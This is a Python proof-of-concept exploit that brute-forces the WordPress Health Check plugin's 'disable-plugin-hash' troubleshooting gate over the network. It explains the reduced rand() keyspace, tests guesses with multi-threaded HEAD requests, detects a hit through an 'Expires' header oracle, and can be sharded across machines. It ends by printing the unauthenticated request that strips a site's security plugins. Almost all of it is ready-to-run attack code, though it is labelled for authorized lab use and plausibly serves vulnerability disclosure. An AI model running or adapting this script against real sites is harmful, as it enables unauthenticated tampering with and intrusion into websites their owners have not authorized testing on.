#!/usr/bin/env python3
"""
poc_online_bruteforce.py
========================
Blind, DYNAMIC proof-of-concept: recover WordPress health-check's
`health-check-disable-plugin-hash` gate by online brute force -- WITHOUT any prior
knowledge of the stored hash or the underlying rand() value.

WHY THIS WORKS
--------------
The gate secret is `md5( rand() )` (health-check 1.7.1,
class-health-check-loopback.php:162). In PHP >= 7.1 `rand()` == `mt_rand()`, whose
output range is [0, 2^31). So the effective keyspace is 2^31 integers, NOT MD5's 2^128.
The attacker enumerates candidate integers n, sends `md5(str(n))` as the gate guess, and
needs no credentials.

ORACLE (how a blind attacker knows it hit)
------------------------------------------
A correct hash makes the MU-plugin's is_troubleshooting() return true, which registers
nocache_headers() on `init`. That emits, on a plain front-end request, an
    Expires: Wed, 11 Jan 1984 05:00:00 GMT
header (and Cache-Control: no-store). A wrong guess produces neither. The PoC fires a HEAD
request per guess and declares a hit the moment the Expires header appears.
Nothing about the target hash is known in advance; it is discovered only via this signal.

SHARDING ("running multiple that have their individual numbers")
----------------------------------------------------------------
The [start, start+keyspace) range is split into `--shards` disjoint contiguous blocks.
Launch one process per machine with a distinct `--shard` index (0..shards-1); each machine
owns only its block, so N machines cover the space in ~1/N of the time -- UP TO the target
server's own request ceiling (see the measured ceiling in NOTES.md: a single stock WordPress
saturates ~1000 req/s, so aggregate throughput is bounded by the server, not the attacker).

AUTHORIZED LAB USE ONLY. Run against a host you own/are authorized to test.

Examples
--------
  # single machine, full space, 32 workers:
  python poc_online_bruteforce.py --host 10.0.0.5:8080 --threads 32

  # machine 3 of 10 (each machine: different --shard):
  python poc_online_bruteforce.py --host 10.0.0.5:8080 --shards 10 --shard 2 --threads 48
"""
import argparse, sys, time, threading, hashlib, http.client

ORACLE_HEADER = "Expires"   # present iff is_troubleshooting() == true for the request

def md5dec(n: int) -> str:
    return hashlib.md5(str(n).encode()).hexdigest()

class State:
    def __init__(self):
        self.lock = threading.Lock()
        self.tried = 0
        self.stop = threading.Event()
        self.hit = None          # (n, hash, expires)
        self.t0 = time.time()

def worker(args, lo, hi, offset, stride, st: State):
    conn = http.client.HTTPConnection(args.host, timeout=args.timeout)
    local = 0
    n = lo + offset
    while n < hi and not st.stop.is_set():
        h = md5dec(n)
        path = f"/?health-check-disable-plugin-hash={h}&health-check-allowed-plugins="
        try:
            conn.request("HEAD", path)
            r = conn.getresponse()
            exp = r.getheader(ORACLE_HEADER)
            r.read()
            local += 1
            if exp is not None:
                with st.lock:
                    st.hit = (n, h, exp)
                st.stop.set()
                break
        except Exception:
            try: conn.close()
            except Exception: pass
            conn = http.client.HTTPConnection(args.host, timeout=args.timeout)
        n += stride
        if (local & 0x3F) == 0:
            with st.lock:
                st.tried += local
                local = 0
    with st.lock:
        st.tried += local
    try: conn.close()
    except Exception: pass

def reporter(args, lo, hi, st: State):
    span = hi - lo
    while not st.stop.is_set():
        time.sleep(args.progress)
        with st.lock:
            tried = st.tried
        el = time.time() - st.t0
        rate = tried / el if el else 0
        pct = 100.0 * tried / span if span else 0
        eta = (span - tried) / rate if rate else float("inf")
        frontier = lo + tried
        sys.stderr.write(
            f"[{el:7.1f}s] tried={tried:,} ({pct:5.2f}% of shard) frontier~={frontier:,} "
            f"rate={rate:,.0f} req/s  shard-ETA={eta/3600:6.2f} h  (resume: --start {frontier})\n")
        sys.stderr.flush()

def main():
    ap = argparse.ArgumentParser(description="Blind online brute force of health-check disable-plugin-hash")
    ap.add_argument("--host", default="localhost:8080")
    ap.add_argument("--start", type=int, default=0, help="first rand() candidate (default 0)")
    ap.add_argument("--keyspace", type=int, default=2**31, help="size of rand() space (default 2^31)")
    ap.add_argument("--shards", type=int, default=1, help="total machines/processes")
    ap.add_argument("--shard", type=int, default=0, help="this process's shard index [0..shards-1]")
    ap.add_argument("--threads", type=int, default=32)
    ap.add_argument("--timeout", type=float, default=10.0)
    ap.add_argument("--progress", type=float, default=10.0, help="progress interval seconds")
    ap.add_argument("--limit", type=int, default=0, help="optional cap on candidates this shard scans (0=all)")
    args = ap.parse_args()

    block = args.keyspace // args.shards
    lo = args.start + args.shard * block
    hi = args.start + (args.shard + 1) * block if args.shard < args.shards - 1 else args.start + args.keyspace
    if args.limit:
        hi = min(hi, lo + args.limit)

    st = State()
    sys.stderr.write(
        f"[poc] host={args.host} shard {args.shard+1}/{args.shards} "
        f"range=[{lo:,},{hi:,}) ({hi-lo:,} candidates) threads={args.threads}\n"
        f"[poc] no target hash supplied; discovering via '{ORACLE_HEADER}' header oracle\n")
    sys.stderr.flush()

    rt = threading.Thread(target=reporter, args=(args, lo, hi, st), daemon=True)
    rt.start()
    ts = []
    for i in range(args.threads):
        t = threading.Thread(target=worker, args=(args, lo, hi, i, args.threads, st), daemon=True)
        t.start(); ts.append(t)
    for t in ts: t.join()
    st.stop.set()

    el = time.time() - st.t0
    rate = st.tried / el if el else 0
    print(f"\n[done] shard {args.shard+1}/{args.shards} tried={st.tried:,} elapsed={el:.1f}s rate={rate:,.0f} req/s")
    if st.hit:
        n, h, exp = st.hit
        print(f"*** RECOVERED *** rand()={n}  disable-plugin-hash={h}")
        print(f"    oracle: {ORACLE_HEADER}: {exp}")
        print(f"    exploit: GET /?health-check-disable-plugin-hash={h}&health-check-allowed-plugins=")
        print(f"             -> is_troubleshooting()==true, security plugins stripped unauthenticated.")
        sys.exit(0)
    else:
        print("[done] hash not in this shard's range (try another shard / full keyspace)")
        sys.exit(1)

if __name__ == "__main__":
    main()
